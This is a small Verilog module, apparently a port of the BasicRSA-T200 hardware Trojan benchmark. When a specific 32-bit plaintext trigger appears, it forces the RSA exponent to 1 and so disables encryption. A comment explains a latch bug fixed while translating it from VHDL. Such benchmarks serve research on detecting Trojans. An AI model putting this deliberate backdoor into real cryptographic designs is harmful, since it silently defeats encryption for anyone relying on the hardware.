// BasicRSA-T200 Trojan: when the plaintext is 32'h01fa0301 the exponent is forced to 1 (encryption disabled).
// FIX: the VHDL process "Trojan: process (indata) ... if indata = x"01fa0301" then inputExponent <= 1" has no
// else branch, so inputExponent is a latch that is never initialised and the exponent is X (undefined) for
// every other plaintext -- the RSA core could never work. Implemented as the described behaviour instead:
// inputExponent = 1 for the trigger value, inExp otherwise (comparator + 32-bit mux).
module Trojan (input ds, reset, input [31:0] indata, inExp, tempout, output [31:0] exp_o, cyph_o);
  assign exp_o  = (indata == 32'h01fa0301) ? 32'h00000001 : inExp;
  assign cyph_o = tempout;
endmodule
